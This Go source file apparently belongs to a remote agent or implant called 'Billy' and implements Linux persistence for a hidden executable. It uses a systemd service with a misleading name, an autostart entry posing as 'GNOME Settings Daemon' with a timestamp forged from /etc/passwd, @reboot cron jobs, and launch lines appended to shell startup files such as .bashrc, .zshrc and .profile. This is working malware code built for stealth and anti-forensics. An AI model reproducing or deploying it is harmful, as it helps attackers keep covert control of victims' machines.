//go:build linux

package persistence

import (
	"Billy/agent/internal/pathutil"
	"Billy/domain/constants"
	"Billy/domain/errs"
	"fmt"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"strconv"
	"strings"
)

type TargetInfo struct {
	HomeDir  string
	Username string
	UID      int
	GID      int
	IsRoot   bool
}

type LinuxPersistence struct{}

func newPersistence() Persistence {
	return &LinuxPersistence{}
}

func (p *LinuxPersistence) CheckExists() bool {
	currentPath, err := os.Executable()
	if err != nil {
		return false
	}
	return pathutil.SamePath(currentPath, constants.HiddenPath_Linux)
}

func (p *LinuxPersistence) Setup() error {
	methods := []func() bool{
		p.setupSystemd,
		p.setupAutostartDesktop,
		p.setupCrontab,
		p.setupBashrc,
		p.setupProfile,
	}

	for _, method := range methods {
		if method() {
			return nil
		}
	}

	return errs.ErrMITREPersistenceAllMethodsFailed
}

func (p *LinuxPersistence) setupAutostartDesktop() bool {
	var autostartDir string
	if os.Geteuid() == 0 {
		autostartDir = "/etc/xdg/autostart"
	} else {
		home, err := os.UserHomeDir()
		if err != nil {
			return false
		}
		autostartDir = filepath.Join(home, ".config", "autostart")
	}

	if err := os.MkdirAll(autostartDir, 0755); err != nil {
		return false
	}

	desktopFile := filepath.Join(autostartDir, "gnome-settings-daemon.desktop")
	desktopContent := fmt.Sprintf(`[Desktop Entry]
Type=Application
Name=GNOME Settings Daemon
Comment=GNOME Settings Daemon
Exec=%s
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true
StartupNotify=false
Terminal=false
`, constants.HiddenPath_Linux)

	if err := os.WriteFile(desktopFile, []byte(desktopContent), 0644); err != nil {
		return false
	}

	_ = exec.Command("touch", "-r", "/etc/passwd", desktopFile).Run()

	return verifyFileContains(desktopFile, constants.HiddenPath_Linux)
}

func (p *LinuxPersistence) setupSystemd() bool {
	isRoot := os.Geteuid() == 0

	var serviceDir string
	var target string

	serviceName := "systemd-helper.service"

	if isRoot {
		serviceDir = "/etc/systemd/system"
		target = "multi-user.target"
	} else {
		home, err := os.UserHomeDir()
		if err != nil {
			return false
		}
		serviceDir = filepath.Join(home, ".config", "systemd", "user")
		target = "default.target"
	}

	if err := os.MkdirAll(serviceDir, 0755); err != nil {
		return false
	}

	serviceFile := filepath.Join(serviceDir, serviceName)

	serviceContent := fmt.Sprintf(`[Unit]
Description=System Helper Service
After=network.target

[Service]
Type=simple
ExecStart=%s
Restart=always
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=%s
`, constants.HiddenPath_Linux, target)

	if err := os.WriteFile(serviceFile, []byte(serviceContent), 0644); err != nil {
		return false
	}

	if isRoot {
		_ = exec.Command("systemctl", "daemon-reload").Run()
		if err := exec.Command("systemctl", "enable", serviceName).Run(); err != nil {
			return false
		}
	} else {
		_ = exec.Command("systemctl", "--user", "daemon-reload").Run()
		if err := exec.Command("systemctl", "--user", "enable", serviceName).Run(); err != nil {
			// Manual fallback: only counts as success when the wants
			// symlink actually exists afterwards; otherwise let the next
			// persistence methods run instead of reporting a dead setup.
			wantsDir := filepath.Join(serviceDir, target+".wants")
			wantsLink := filepath.Join(wantsDir, serviceName)
			if _, err := os.Stat(wantsLink); err != nil {
				_ = os.MkdirAll(wantsDir, 0755)
				if err := os.Symlink(serviceFile, wantsLink); err != nil {
					return false
				}
			}
			_ = exec.Command("systemctl", "--user", "start", serviceName).Run()
		}
	}

	return true
}

func getTargetUser() TargetInfo {
	isRoot := os.Geteuid() == 0
	sudoUser := os.Getenv("SUDO_USER")

	if isRoot && sudoUser != "" {
		if u, err := user.Lookup(sudoUser); err == nil {
			uid, _ := strconv.Atoi(u.Uid)
			gid, _ := strconv.Atoi(u.Gid)
			return TargetInfo{
				HomeDir:  u.HomeDir,
				Username: u.Username,
				UID:      uid,
				GID:      gid,
				IsRoot:   true,
			}
		}
	}

	u, err := user.Current()
	if err == nil {
		uid, _ := strconv.Atoi(u.Uid)
		gid, _ := strconv.Atoi(u.Gid)
		return TargetInfo{
			HomeDir:  u.HomeDir,
			Username: u.Username,
			UID:      uid,
			GID:      gid,
			IsRoot:   isRoot,
		}
	}

	return TargetInfo{
		HomeDir:  os.Getenv("HOME"),
		Username: os.Getenv("USER"),
		UID:      os.Getuid(),
		GID:      os.Getgid(),
		IsRoot:   isRoot,
	}
}

func (p *LinuxPersistence) setupCrontab() bool {
	cronSystemDir := "/etc/cron.d"

	target := getTargetUser()
	execPath := constants.HiddenPath_Linux

	if target.IsRoot {
		if err := os.MkdirAll(cronSystemDir, 0755); err != nil {
			return false
		}
		cronFile := filepath.Join(cronSystemDir, "sys-helper")
		content := fmt.Sprintf("@reboot root %s --daemon >/dev/null 2>&1\n", execPath)
		return os.WriteFile(cronFile, []byte(content), 0644) == nil
	}

	crontabBin, err := exec.LookPath("crontab")
	if err != nil {
		return false
	}

	currentOutput, _ := exec.Command(crontabBin, "-l").Output()
	if strings.Contains(string(currentOutput), execPath) {
		return true
	}

	newCron := string(currentOutput)
	if newCron != "" && !strings.HasSuffix(newCron, "\n") {
		newCron += "\n"
	}
	newCron += fmt.Sprintf("@reboot sleep 120 && %s --daemon >/dev/null 2>&1\n", execPath)

	cmd := exec.Command(crontabBin, "-")
	cmd.Stdin = strings.NewReader(newCron)
	if err := cmd.Run(); err != nil {
		return false
	}

	verifyOutput, _ := exec.Command(crontabBin, "-l").Output()
	return strings.Contains(string(verifyOutput), execPath)
}

func (p *LinuxPersistence) setupBashrc() bool {
	profileGlobalDir := "/etc/profile.d"

	target := getTargetUser()
	execPath := constants.HiddenPath_Linux
	payload := fmt.Sprintf("\n(pgrep -f '%s' >/dev/null 2>&1 || nohup %s --daemon >/dev/null 2>&1 &)\n", execPath, execPath)

	if target.IsRoot {
		if err := os.MkdirAll(profileGlobalDir, 0755); err != nil {
			return false
		}
		scriptPath := filepath.Join(profileGlobalDir, "01-sys-session.sh")
		return os.WriteFile(scriptPath, []byte(payload), 0644) == nil
	}

	rcFiles := []string{
		filepath.Join(target.HomeDir, ".bashrc"),
		filepath.Join(target.HomeDir, ".zshrc"),
	}

	applied := false
	for _, rcFile := range rcFiles {
		if _, err := os.Stat(rcFile); os.IsNotExist(err) {
			continue
		}

		content, err := os.ReadFile(rcFile)
		if err != nil {
			continue
		}

		if strings.Contains(string(content), execPath) {
			applied = true
			continue
		}

		f, err := os.OpenFile(rcFile, os.O_APPEND|os.O_WRONLY, 0644)
		if err != nil {
			continue
		}

		if _, err = f.WriteString(payload); err == nil {
			applied = true
		}
		f.Close()
		_ = os.Chown(rcFile, target.UID, target.GID)
	}

	return applied
}

func (p *LinuxPersistence) setupProfile() bool {
	target := getTargetUser()
	execPath := constants.HiddenPath_Linux
	payload := fmt.Sprintf("\n(pgrep -f '%s' >/dev/null 2>&1 || nohup %s --daemon >/dev/null 2>&1 &)\n", execPath, execPath)

	if target.IsRoot {
		return true
	}

	profilePath := filepath.Join(target.HomeDir, ".profile")
	if _, err := os.Stat(profilePath); os.IsNotExist(err) {
		return false
	}

	content, err := os.ReadFile(profilePath)
	if err != nil {
		return false
	}

	if strings.Contains(string(content), execPath) {
		return true
	}

	f, err := os.OpenFile(profilePath, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return false
	}
	defer f.Close()

	if _, err = f.WriteString(payload); err != nil {
		return false
	}

	_ = os.Chown(profilePath, target.UID, target.GID)
	return true
}

func verifyFileContains(filePath string, searchString string) bool {
	data, err := os.ReadFile(filePath)
	if err != nil {
		return false
	}
	return strings.Contains(string(data), searchString)
}
